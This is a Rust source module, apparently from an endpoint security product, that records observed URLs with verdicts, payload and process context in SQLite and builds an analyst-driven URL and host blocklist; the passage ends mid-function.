//! URL intelligence list: every URL scanned or observed (malicious, suspicious, clean/benign,
//! or unknown), with when and how often it was seen and full request/payload/process context.
//!
//! `url_insights.jsonl` (next to the executable) stores each updated entry; at startup the last
//! line per URL wins. An unscanned `unknown` network flow never downgrades an existing known
//! engine verdict (`malicious`, `suspicious`, `clean`).
//!
//! An analyst can review any listed URL (malicious, suspicious or clean) and enforce a URL or
//! host blocklist rule across Cloud Firewall, TLS Proxy, and `/api/v1/scan/url`.

use std::collections::{HashMap, HashSet};
use std::io::{BufRead, BufReader};
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock, RwLock};
use std::time::Duration;

use rusqlite::{Connection, OptionalExtension, params};
use serde::{Deserialize, Serialize};

const FILE: &str = "url_insights.jsonl";
const DB_FILE: &str = "url_insights.db";
const MAX_URL_INSIGHTS: usize = 200_000;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Default)]
pub struct UrlDetectionDetail {
    #[serde(default)]
    pub rule_id: String,
    #[serde(default)]
    pub title: String,
    #[serde(default)]
    pub severity: String,
    #[serde(default)]
    pub score: u32,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub details: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ParsedUrlParts {
    pub scheme: String,
    pub host: String,
    pub port: Option<u16>,
    pub path: String,
    pub query: String,
    pub is_ip: bool,
    pub file_name: Option<String>,
    pub file_extension: Option<String>,
}

fn strip_host_port(authority: &str) -> (String, Option<u16>) {
    let auth = authority.trim();
    if auth.is_empty() {
        return (String::new(), None);
    }
    if auth.starts_with('[') {
        if let Some(end) = auth.find(']') {
            let host = auth[1..end].to_ascii_lowercase();
            let rest = &auth[end + 1..];
            let port = rest.strip_prefix(':').and_then(|p| p.parse::<u16>().ok());
            return (host, port);
        }
        return (auth.to_ascii_lowercase(), None);
    }
    if let Some((h, p)) = auth.rsplit_once(':') {
        if !h.contains(':') {
            if let Ok(port) = p.parse::<u16>() {
                return (h.to_ascii_lowercase(), Some(port));
            }
        }
    }
    (auth.to_ascii_lowercase(), None)
}

/// Decomposes a URL into scheme, host, port, path, query, IP flag, file name, and extension.
pub fn parse_url_parts(raw_url: &str) -> ParsedUrlParts {
    let trimmed = raw_url.trim();
    let without_frag = trimmed.split('#').next().unwrap_or(trimmed).trim();
    let (scheme, rest) = if let Some((s, r)) = without_frag.split_once("://") {
        (s.to_ascii_lowercase(), r)
    } else {
        ("https".to_string(), without_frag)
    };
    let (authority_raw, path_and_query) = match rest.find(['/', '?']) {
        Some(idx) => (&rest[..idx], &rest[idx..]),
        None => (rest, "/"),
    };
    let authority = authority_raw
        .rsplit_once('@')
        .map(|(_, a)| a)
        .unwrap_or(authority_raw);
    let (host, explicit_port) = strip_host_port(authority);
    let port = explicit_port.or_else(|| match scheme.as_str() {
        "http" => Some(80),
        "https" => Some(443),
        _ => None,
    });
    let (path_raw, query) = match path_and_query.split_once('?') {
        Some((p, q)) => (if p.is_empty() { "/" } else { p }, q.to_string()),
        None => (
            if path_and_query.is_empty() {
                "/"
            } else {
                path_and_query
            },
            String::new(),
        ),
    };
    let path = path_raw.to_string();
    let is_ip = !host.is_empty() && host.parse::<IpAddr>().is_ok();
    let last_seg = path
        .trim_end_matches('/')
        .rsplit('/')
        .next()
        .unwrap_or("")
        .trim();
    let file_name = if !last_seg.is_empty() && last_seg != "/" {
        Some(last_seg.to_string())
    } else {
        None
    };
    let file_extension = file_name.as_deref().and_then(|name| {
        let (_, ext) = name.rsplit_once('.')?;
        if (1..=12).contains(&ext.len()) && ext.chars().all(|c| c.is_ascii_alphanumeric()) {
            Some(format!(".{}", ext.to_ascii_lowercase()))
        } else {
            None
        }
    });
    ParsedUrlParts {
        scheme,
        host,
        port,
        path,
        query,
        is_ip,
        file_name,
        file_extension,
    }
}

/// Canonical comparison key for URL lookups (lowercased scheme+host, default port stripped,
/// fragment dropped, non-empty path ensured).
pub fn normalize_url_key(raw_url: &str) -> String {
    let p = parse_url_parts(raw_url);
    if p.host.is_empty() {
        return raw_url.trim().to_ascii_lowercase();
    }
    let host_fmt = if p.host.contains(':') && !p.host.starts_with('[') {
        format!("[{}]", p.host)
    } else {
        p.host.clone()
    };
    let port_suffix = match (p.scheme.as_str(), p.port) {
        ("http", Some(80)) | ("https", Some(443)) | (_, None) => String::new(),
        (_, Some(port)) => format!(":{port}"),
    };
    if p.query.is_empty() {
        format!("{}://{}{}{}", p.scheme, host_fmt, port_suffix, p.path)
    } else {
        format!(
            "{}://{}{}{}?{}",
            p.scheme, host_fmt, port_suffix, p.path, p.query
        )
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct UrlInsight {
    pub url: String,
    pub host: String,
    /// Engine verdict, lower case: malicious, suspicious, unknown, clean.
    pub verdict: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub threat: Option<String>,
    #[serde(default)]
    pub reason: String,
    #[serde(default)]
    pub score: u32,
    /// ACTIVE, INACTIVE, POTENTIALLY_UP, ... at the last scan.
    #[serde(default)]
    pub liveness: String,
    pub first_seen: String,
    pub last_seen: String,
    pub seen_count: u64,
    /// Analyst verdict (`human_review::VERDICTS`); wins over `verdict`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub human_verdict: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub human_threat: Option<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub human_note: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub analyst: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reviewed_at: Option<String>,
    /// Blacklist enforcement scope when `human_verdict == "malicious"`: "url" (default) or "host".
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub block_scope: String,

    // Parsed URL anatomy
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub scheme: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub path: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub query: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub is_ip: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_extension: Option<String>,

    // Telemetry sources & endpoint IDs
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub sources: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub machine_ids: Vec<String>,

    // HTTP & Network metadata
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub http_method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub http_status: Option<u16>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub content_type: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub content_disposition: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub content_length: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub referer: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub user_agent: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub redirect_location: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub remote_ip: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action_taken: Option<String>,

    // Downloaded payload / malware metadata
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_sha256: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_size: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_magic: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_verdict: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_threat: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub payload_detections: Vec<String>,

    // Endpoint process context
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub process_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub exe_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pid: Option<u32>,

    // URL scan engine signals & rule hits
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ml_probability: Option<f32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub whitelisted: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub whitelist_bypassed: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bypass_reason: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fp_mitigated: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub content_difference_percent: Option<u8>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub detections: Vec<UrlDetectionDetail>,
}

#[derive(Debug, Clone, Default)]
pub struct UrlSighting {
    pub url: String,
    pub host: String,
    pub scheme: String,
    pub port: Option<u16>,
    pub path: String,
    pub query: String,
    pub is_ip: Option<bool>,
    pub verdict: String,
    pub threat: Option<String>,
    pub reason: String,
    pub score: u32,
    pub liveness: String,
    pub source: String,
    pub machine_id: String,
    pub http_method: Option<String>,
    pub http_status: Option<u16>,
    pub content_type: Option<String>,
    pub content_disposition: Option<String>,
    pub content_length: Option<u64>,
    pub referer: Option<String>,
    pub user_agent: Option<String>,
    pub redirect_location: Option<String>,
    pub remote_ip: Option<String>,
    pub action_taken: Option<String>,
    pub file_name: Option<String>,
    pub file_extension: Option<String>,
    pub payload_sha256: Option<String>,
    pub payload_size: Option<u64>,
    pub payload_magic: Option<String>,
    pub payload_verdict: Option<String>,
    pub payload_threat: Option<String>,
    pub payload_detections: Vec<String>,
    pub process_name: Option<String>,
    pub exe_path: Option<String>,
    pub pid: Option<u32>,
    pub ml_probability: Option<f32>,
    pub whitelisted: Option<bool>,
    pub whitelist_bypassed: Option<bool>,
    pub bypass_reason: Option<String>,
    pub fp_mitigated: Option<bool>,
    pub content_difference_percent: Option<u8>,
    pub detections: Vec<UrlDetectionDetail>,
}

#[derive(Debug, Clone)]
pub struct BlacklistHit {
    pub url: String,
    pub host: String,
    pub threat: String,
    pub note: String,
}

#[derive(Default)]
struct BlacklistIndex {
    urls: HashMap<String, BlacklistHit>,
    hosts: HashMap<String, BlacklistHit>,
    monitored_hosts: HashSet<String>,
}

impl UrlInsight {
    /// The human verdict when there is one, else the engine verdict.
    pub fn effective(&self) -> &str {
        self.human_verdict.as_deref().unwrap_or(&self.verdict)
    }
}

fn path() -> PathBuf {
    crate::config::app_dir().join(FILE)
}

fn db_path() -> PathBuf {
    crate::config::app_dir().join(DB_FILE)
}

fn open_url_db(p: &Path) -> rusqlite::Result<Connection> {
    let conn = Connection::open(p)?;
    conn.busy_timeout(Duration::from_secs(30))?;
    conn.pragma_update(None, "cache_size", -16384i64)?;
    conn.pragma_update(None, "temp_store", "MEMORY")?;
    let _ = conn.pragma_update(None, "mmap_size", 64i64 * 1024 * 1024);
    let mode: String = conn
        .query_row("PRAGMA journal_mode", [], |r| r.get(0))
        .unwrap_or_default();
    if !mode.eq_ignore_ascii_case("wal") {
        conn.pragma_update(None, "journal_mode", "WAL")?;
    }
    conn.pragma_update(None, "synchronous", "NORMAL")?;
    conn.pragma_update(
        None,
        "journal_size_limit",
        crate::insight_db::WAL_SIZE_LIMIT,
    )?;
    conn.execute_batch(
        "CREATE TABLE IF NOT EXISTS urls (
             url  TEXT PRIMARY KEY,
             data TEXT NOT NULL
         ) WITHOUT ROWID;
         CREATE TABLE IF NOT EXISTS meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);",
    )?;
    Ok(conn)
}

fn migrate_url_jsonl(conn: &Connection, jsonl_path: &Path) {
    if !jsonl_path.is_file() {
        return;
    }
    let existing_rows: i64 = conn
        .query_row("SELECT COUNT(*) FROM urls", [], |r| r.get(0))
        .unwrap_or(0);
    let already: Option<String> = conn
        .query_row(
            "SELECT value FROM meta WHERE key = 'migrated_jsonl'",
            [],
            |r| r.get(0),
        )
        .optional()
        .ok()
        .flatten();
    if already.as_deref() == Some("1") && existing_rows > 0 {
        return;
    }
    let Ok(f) = std::fs::File::open(jsonl_path) else {
        return;
    };
    let mut batch: Vec<(String, String)> = Vec::with_capacity(5000);
    let mut total = 0usize;
    let mut skipped = 0usize;
    let mut logged_err = false;
    let mut flush_ok = true;
    let flush = |batch: &mut Vec<(String, String)>| -> rusqlite::Result<()> {
        if batch.is_empty() {
            return Ok(());
        }
        let tx = conn.unchecked_transaction()?;
        {
            let mut st = tx.prepare_cached(
                "INSERT INTO urls (url, data) VALUES (?1, ?2)
                 ON CONFLICT(url) DO UPDATE SET data = excluded.data",
            )?;
            for (u, d) in batch.drain(..) {
                st.execute(params![u, d])?;
            }
        }
        tx.commit()
    };
    for line in BufReader::with_capacity(1 << 20, f)
        .lines()
        .map_while(Result::ok)
    {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        match serde_json::from_str::<UrlInsight>(trimmed) {
            Ok(i) => {
                batch.push((i.url, trimmed.to_string()));
                total += 1;
                if batch.len() >= 5000 {
                    if let Err(e) = flush(&mut batch) {
                        eprintln!("[url_intel] migrate flush error: {e}");
                        flush_ok = false;
                    }
                }
            }
            Err(e) => {
                if !logged_err {
                    eprintln!("[url_intel] strict parse error (falling back to JSON value): {e}");
                    logged_err = true;
                }
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(trimmed) {
                    if let Some(u) = v
                        .get("url")
                        .and_then(|x| x.as_str())
                        .filter(|s| !s.is_empty())
                    {
                        batch.push((u.to_string(), trimmed.to_string()));
                        total += 1;
                        if batch.len() >= 5000 {
                            if let Err(e2) = flush(&mut batch) {
                                eprintln!("[url_intel] migrate flush error: {e2}");
                                flush_ok = false;
                            }
                        }
                        continue;
                    }
                }
                skipped += 1;
            }
        }
    }
    if let Err(e) = flush(&mut batch) {
        eprintln!("[url_intel] final migrate flush error: {e}");
        flush_ok = false;
    }
    if flush_ok && total > 0 {
        let _ = conn.execute(
            "INSERT INTO meta (key, value) VALUES ('migrated_jsonl', '1')
             ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            [],
        );
        let _ = conn.execute_batch("PRAGMA wal_checkpoint(TRUNCATE);");
    }
    eprintln!(
        "[url_intel] migrated {total} URL record(s) (skipped {skipped}, ok={flush_ok}) from {} into SQLite",
        jsonl_path.display()
    );
}

fn db() -> &'static Mutex<Option<Connection>> {
    static DB: OnceLock<Mutex<Option<Connection>>> = OnceLock::new();
    DB.get_or_init(|| {
        let p = db_path();
        match open_url_db(&p) {
            Ok(conn) => {
                if !crate::config::is_archive() {
                    migrate_url_jsonl(&conn, &path());
                }
                Mutex::new(Some(conn))
            }
            Err(e) => {
                eprintln!("[url_intel] SQLite {} failed: {e}", p.display());
                Mutex::new(None)
            }
        }
    })
}

fn map() -> &'static RwLock<HashMap<String, UrlInsight>> {
    static MAP: OnceLock<RwLock<HashMap<String, UrlInsight>>> = OnceLock::new();
    MAP.get_or_init(|| {
        let mut m = HashMap::new();
        let guard = db().lock().unwrap_or_else(|e| e.into_inner());
        if let Some(conn) = guard.as_ref() {
            if let Ok(mut st) = conn.prepare("SELECT data FROM urls") {
                if let Ok(mut rows) = st.query([]) {
                    while let Ok(Some(r)) = rows.next() {
                        if let Ok(data) = r.get::<_, String>(0) {
                            if let Ok(i) = serde_json::from_str::<UrlInsight>(&data) {
                                m.insert(i.url.clone(), i);
                            }
                        }
                    }
                }
            }
        } else if let Ok(f) = std::fs::File::open(path()) {
            for line in BufReader::new(f).lines().map_while(Result::ok) {
                if let Ok(i) = serde_json::from_str::<UrlInsight>(&line) {
                    m.insert(i.url.clone(), i);
                }
            }
        }
        RwLock::new(m)
    })
}

fn is_threat(verdict: &str) -> bool {
    matches!(verdict, "malicious" | "suspicious")
}

fn normalize_verdict(raw: &str) -> String {
    match raw.trim().to_ascii_lowercase().as_str() {
        "malicious" => "malicious".to_string(),
        "suspicious" => "suspicious".to_string(),
        "clean" | "benign" | "safe" => "clean".to_string(),
        "" | "unknown" => "unknown".to_string(),
        other => other.to_string(),
    }
}

fn blacklist_index() -> &'static RwLock<BlacklistIndex> {
    static IDX: OnceLock<RwLock<BlacklistIndex>> = OnceLock::new();
    IDX.get_or_init(|| {
        let entries: Vec<UrlInsight> = map()
            .read()
            .unwrap()
            .values()
            .filter(|e| e.human_verdict.as_deref() == Some("malicious"))
            .cloned()
            .collect();
        RwLock::new(build_blacklist_index(&entries))
    })
}

fn build_blacklist_index(entries: &[UrlInsight]) -> BlacklistIndex {
    let mut idx = BlacklistIndex::default();
    for e in entries {
        if e.human_verdict.as_deref() != Some("malicious") {
            continue;
        }
        let scope = if e.block_scope.eq_ignore_ascii_case("host") {
            "host".to_string()
        } else {
            "url".to_string()
        };
        let host_lower = if e.host.trim().is_empty() {
            parse_url_parts(&e.url).host
        } else {
            strip_host_port(&e.host).0
        };
        let hit = BlacklistHit {
            url: e.url.clone(),
            host: host_lower.clone(),
            threat: e
                .human_threat
                .clone()
                .or_else(|| e.threat.clone())
                .unwrap_or_else(|| "URL.AnalystBlacklist".to_string()),
            note: e.human_note.clone(),
        };
        let norm_url = normalize_url_key(&e.url);
        idx.urls.insert(norm_url, hit.clone());
        if !host_lower.is_empty() {
            idx.monitored_hosts.insert(host_lower.clone());
            if scope == "host" {
                idx.hosts.insert(host_lower, hit);
            }
        }
    }
    idx
}

fn refresh_blacklist_index() {
    let _ = blacklist_index();
    let entries: Vec<UrlInsight> = map()
        .read()
        .unwrap()
        .values()
        .filter(|e| e.human_verdict.as_deref() == Some("malicious"))
        .cloned()
        .collect();
    *blacklist_index().write().unwrap() = build_blacklist_index(&entries);
}

fn push_unique_capped(vec: &mut Vec<String>, val: &str, cap: usize) {
    let v = val.trim();
    if v.is_empty() {
        return;
    }
    if !vec.iter().any(|x| x.eq_ignore_ascii_case(v)) {
        if vec.len() >= cap {
            vec.remove(0);
        }
        vec.push(v.to_string());
    }
}

fn set_opt_str(slot: &mut Option<String>, val: Option<String>) {
    if let Some(v) = val {
        let t = v.trim();
        if !t.is_empty() {
            *slot = Some(t.to_string());
        }
    }
}

fn merge_sighting_into(e: &mut UrlInsight, s: UrlSighting, now: String) {
    let parsed = parse_url_parts(&s.url);
    if e.host.is_empty() {
        e.host = if !s.host.trim().is_empty() {
            s.host.trim().to_ascii_lowercase()
        } else {
            parsed.host.clone()
        };
    }
    if e.scheme.is_empty() {
        e.scheme = if !s.scheme.trim().is_empty() {
            s.scheme.trim().to_ascii_lowercase()
        } else {
            parsed.scheme.clone()
        };
    }
    if e.port.is_none() {
        e.port = s.port.or(parsed.port);
    }
    if e.path.is_empty() {
        e.path = if !s.path.trim().is_empty() {
            s.path.clone()
        } else {
            parsed.path.clone()
        };
    }
    if e.query.is_empty() {
        e.query = if !s.query.trim().is_empty() {
            s.query.clone()
        } else {
            parsed.query.clone()
        };
    }
    if e.is_ip.is_none() {
        e.is_ip = s.is_ip.or(Some(parsed.is_ip));
    }
    if e.file_name.is_none() {
        set_opt_str(&mut e.file_name, s.file_name.or(parsed.file_name));
    } else if s.file_name.as_deref().is_some_and(|n| !n.trim().is_empty()) {
        set_opt_str(&mut e.file_name, s.file_name);
    }
    if e.file_extension.is_none() {
        set_opt_str(
            &mut e.file_extension,
            s.file_extension.or(parsed.file_extension),
        );
    } else if s
        .file_extension
        .as_deref()
        .is_some_and(|x| !x.trim().is_empty())
    {
        set_opt_str(&mut e.file_extension, s.file_extension);
    }

    let verdict = normalize_verdict(&s.verdict);
    if e.verdict.is_empty() || e.verdict == "unknown" || verdict != "unknown" {
        e.verdict = verdict.clone();
    }
    if let Some(ref t) = s.threat {
        let tt = t.trim();
        if !tt.is_empty() {
            e.threat = Some(tt.to_string());
        }
    } else if verdict == "clean" {
        e.threat = None;
    }
    if !s.reason.trim().is_empty() {
        e.reason = s.reason.trim().to_string();
    }
    if s.score > 0 || e.score == 0 {
        e.score = s.score;
    }
    if !s.liveness.trim().is_empty() {
        e.liveness = s.liveness.trim().to_string();
    }

    push_unique_capped(&mut e.sources, &s.source, 16);
    push_unique_capped(&mut e.machine_ids, &s.machine_id, 50);

    set_opt_str(&mut e.http_method, s.http_method);
    if s.http_status.is_some() {
        e.http_status = s.http_status;
    }
    set_opt_str(&mut e.content_type, s.content_type);
    set_opt_str(&mut e.content_disposition, s.content_disposition);
    if s.content_length.is_some() {
        e.content_length = s.content_length;
    }
    set_opt_str(&mut e.referer, s.referer);
    set_opt_str(&mut e.user_agent, s.user_agent);
    set_opt_str(&mut e.redirect_location, s.redirect_location);
    set_opt_str(&mut e.remote_ip, s.remote_ip);
    set_opt_str(&mut e.action_taken, s.action_taken);

    set_opt_str(&mut e.payload_sha256, s.payload_sha256);
    if s.payload_size.is_some() {
        e.payload_size = s.payload_size;
    }
    set_opt_str(&mut e.payload_magic, s.payload_magic);
    set_opt_str(&mut e.payload_verdict, s.payload_verdict);
    set_opt_str(&mut e.payload_threat, s.payload_threat);
    for det in s.payload_detections {
        push_unique_capped(&mut e.payload_detections, &det, 32);
    }

    set_opt_str(&mut e.process_name, s.process_name);
    set_opt_str(&mut e.exe_path, s.exe_path);
    if s.pid.is_some() {
        e.pid = s.pid;
    }

    if s.ml_probability.is_some() {
        e.ml_probability = s.ml_probability;
    }
    if s.whitelisted.is_some() {
        e.whitelisted = s.whitelisted;
    }
    if s.whitelist_bypassed.is_some() {
        e.whitelist_bypassed = s.whitelist_bypassed;
    }
    set_opt_str(&mut e.bypass_reason, s.bypass_reason);
    if s.fp_mitigated.is_some() {
        e.fp_mitigated = s.fp_mitigated;
    }
    if s.content_difference_percent.is_some() {
        e.content_difference_percent = s.content_difference_percent;
    }
    for d in s.detections {
        if d.rule_id.is_empty() && d.title.is_empty() {
            continue;
        }
        let exists = e
            .detections
            .iter()
            .any(|cur| cur.rule_id == d.rule_id && cur.title == d.title);
        if !exists && e.detections.len() < 32 {
            e.detections.push(d);
        }
    }

    e.last_seen = now;
    e.seen_count += 1;
}

/// Rich URL / download sighting across all verdicts (`malicious`, `suspicious`, `clean`,
/// `unknown`). Not on the archive server and not in tests.
pub fn record_detailed(s: UrlSighting) {
    if cfg!(test) || crate::config::is_archive() {
        return;
    }
    let url_key = s.url.trim().to_string();
    if url_key.is_empty() {
        return;
    }
    let now = chrono::Utc::now().to_rfc3339();
    let entry = {
        let mut m = map().write().unwrap();
        if !m.contains_key(&url_key) && m.len() >= MAX_URL_INSIGHTS {
            if let Some(evict_key) = m
                .iter()
                .filter(|(_, v)| v.human_verdict.is_none() && !is_threat(&v.verdict))
                .min_by(|a, b| a.1.last_seen.cmp(&b.1.last_seen))
                .map(|(k, _)| k.clone())
            {
                m.remove(&evict_key);
            }
        }
        let parsed_host = if !s.host.trim().is_empty() {
            s.host.trim().to_ascii_lowercase()
        } else {
            parse_url_parts(&url_key).host
        };
        let e = m.entry(url_key.clone()).or_insert_with(|| UrlInsight {
            url: url_key,
            host: parsed_host,
            first_seen: now.clone(),
            ..Default::default()
        });
        merge_sighting_into(e, s, now);
        e.clone()
    };
    append(&entry);
}

fn json_opt_str(v: &serde_json::Value, keys: &[&str]) -> Option<String> {
    for k in keys {
        if let Some(s) = v.get(*k).and_then(|x| x.as_str()) {
            let t = s.trim();
            if !t.is_empty() && t != "null" && t != "<undefined>" {
                return Some(t.to_string());
            }
        }
    }
    None
}

fn json_opt_u64(v: &serde_json::Value, keys: &[&str]) -> Option<u64> {
    for k in keys {
        if let Some(x) = v.get(*k) {
            if let Some(n) = x.as_u64() {
                return Some(n);
            }
            if let Some(s) = x.as_str() {
                if let Ok(n) = s.trim().parse::<u64>() {
                    return Some(n);
                }
            }
        }
    }
    None
}

pub fn is_http_url(s: &str) -> bool {
    let t = s.trim();
    t.len() > 8
        && (t
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("http://"))
            || t.get(..8)
                .is_some_and(|p| p.eq_ignore_ascii_case("https://")))
}

/// First `http://` / `https://` token found inside free text such as a command
/// line (quotes, whitespace and common shell punctuation end the token). `None`
/// when the text holds no URL.
pub fn extract_http_url(text: &str) -> Option<&str> {
    let lower = text.to_ascii_lowercase();
    let mut from = 0usize;
    while let Some(rel) = lower[from..].find("http") {
        let start = from + rel;
        let rest = &text[start..];
        let scheme_len = if rest
            .get(..8)
            .is_some_and(|p| p.eq_ignore_ascii_case("https://"))
        {
            8
        } else if rest
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("http://"))
        {
            7
        } else {
            from = start + 4;
            continue;
        };
        let token = rest
            .split(|c: char| {
                c.is_whitespace()
                    || c.is_control()
                    || matches!(
                        c,
                        '"' | '<' | '>' | '`' | '|' | ',' | ';' | '(' | ')' | '[' | ']' | '{' | '}'
                    )
            })
            .next()
            .unwrap_or("")
            .trim_end_matches(|c: char| matches!(c, '.' | ':' | '!' | '?' | '\'' | ')' | ']'));
        let host_part = token[scheme_len..]
            .split(['/', '?', '#'])
            .next()
            .unwrap_or("");
        if !host_part.is_empty() && is_http_url(token) {
            return Some(token);
        }
        from = start + 4;
    }
    None
}

/// Builds the URL-intelligence sighting for a malicious or suspicious download
/// reported by Multron Download Manager (`report_url`): the download address
/// linked to the file's SHA-256, name and verdict, plus the page it came from.
/// `None` when the URL/verdict is not an acceptable external http(s) threat.
pub fn download_report_sighting(
    raw_url: &str,
    page: Option<&str>,
    sha256: &str,
    file_name: &str,
    verdict: &str,
) -> Option<UrlSighting> {
    let url: String = raw_url.trim().chars().take(2048).collect();
    if !is_http_url(&url) || crate::liveness::is_internal_target(&url) {
        return None;
    }
    let verdict = normalize_verdict(verdict);
    if !is_threat(&verdict) {
        return None;
    }
    let page = page
        .map(str::trim)
        .filter(|p| is_http_url(p) && !crate::liveness::is_internal_target(p))
        .map(|p| p.chars().take(2048).collect::<String>());
    let parsed = parse_url_parts(&url);
    if parsed.host.is_empty() {
        return None;
    }
    let sha = sha256.trim().to_ascii_lowercase();
    let payload_sha256 =
        (sha.len() == 64 && sha.chars().all(|c| c.is_ascii_hexdigit())).then_some(sha);
    let name: String = file_name.trim().chars().take(260).collect();
    let score = if verdict == "malicious" { 95 } else { 60 };
    let title = if verdict == "malicious" {
        "Multron.DownloadManager.MaliciousDownload"
    } else {
        "Multron.DownloadManager.SuspiciousDownload"
    };
    let reason = if name.is_empty() {
        format!("Multron Download Manager reported this download as {verdict}")
    } else {
        format!("Multron Download Manager reported the downloaded file {name} as {verdict}")
    };
    Some(UrlSighting {
        url,
        host: parsed.host.clone(),
        scheme: parsed.scheme,
        port: parsed.port,
        path: parsed.path.clone(),
        query: parsed.query,
        is_ip: Some(parsed.is_ip),
        verdict: verdict.clone(),
        threat: Some(title.to_string()),
        reason: reason.clone(),
        score,
        liveness: "ACTIVE".to_string(),
        source: "multron_download_manager".to_string(),
        machine_id: String::new(),
        referer: page,
        action_taken: Some("detected".to_string()),
        file_name: (!name.is_empty()).then_some(name).or(parsed.file_name),
        file_extension: parsed.file_extension,
        payload_sha256,
        payload_verdict: Some(verdict.clone()),
        payload_threat: Some(title.to_string()),
        payload_detections: vec![title.to_string()],
        detections: vec![UrlDetectionDetail {
            rule_id: "multron_download_manager".to_string(),
            title: title.to_string(),
            severity: verdict,
            score,
            details: reason,
        }],
        ..Default::default()
    })
}

/// Shared URL-insight ingestion helper for `handle_edr_report` and `ingest_behavior`.
/// Extracts HTTP, download payload, process, and detection metadata uniformly.
#[allow(clippy::too_many_arguments)]
pub fn record_from_telemetry(
    candidate_urls: &[&str],
    verdict: &str,
    threat: Option<&str>,
    reason: &str,
    score: u32,
    source: &str,
    machine_id: &str,
    process_name: Option<&str>,
    exe_path: Option<&str>,
    pid: Option<u32>,
    sha256: Option<&str>,
    file_name: Option<&str>,
    details: &serde_json::Value,
) {
    let url_from_details = json_opt_str(details, &["url", "target_url"]);
    let picked_url = candidate_urls
        .iter()
        .map(|s| s.trim())
        .find(|s| is_http_url(s))
        .map(str::to_string)
        .or_else(|| {
            candidate_urls
                .iter()
                .find_map(|s| extract_http_url(s))
                .map(str::to_string)
        })
        .or_else(|| url_from_details.filter(|u| is_http_url(u)));

    let Some(url) = picked_url else {
        return;
    };
    if crate::liveness::is_internal_target(&url) {
        return;
    }

    let parsed = parse_url_parts(&url);
    if parsed.host.is_empty() {
        return;
    }

    let mut payload_detections = Vec::new();
    let mut url_detections = Vec::new();
    if let Some(arr) = details.get("detections").and_then(|v| v.as_array()) {
        for item in arr {
            if let Some(s) = item.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                push_unique_capped(&mut payload_detections, s, 32);
                url_detections.push(UrlDetectionDetail {
                    rule_id: source.to_string(),
                    title: s.to_string(),
                    severity: verdict.to_ascii_lowercase(),
                    score,
                    details: String::new(),
                });
            } else if let Some(title) = item
                .get("title")
                .or_else(|| item.get("name"))
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                push_unique_capped(&mut payload_detections, title, 32);
                url_detections.push(UrlDetectionDetail {
                    rule_id: item
                        .get("rule_id")
                        .and_then(|v| v.as_str())
                        .unwrap_or(source)
                        .to_string(),
                    title: title.to_string(),
                    severity: item
                        .get("severity")
                        .and_then(|v| v.as_str())
                        .unwrap_or(verdict)
                        .to_ascii_lowercase(),
                    score: item
                        .get("score")
                        .and_then(|v| v.as_u64())
                        .map(|n| n.min(100) as u32)
                        .unwrap_or(score),
                    details: item
                        .get("details")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string(),
                });
            }
        }
    }

    let rule_title = json_opt_str(details, &["rule"]).or_else(|| {
        threat
            .map(str::trim)
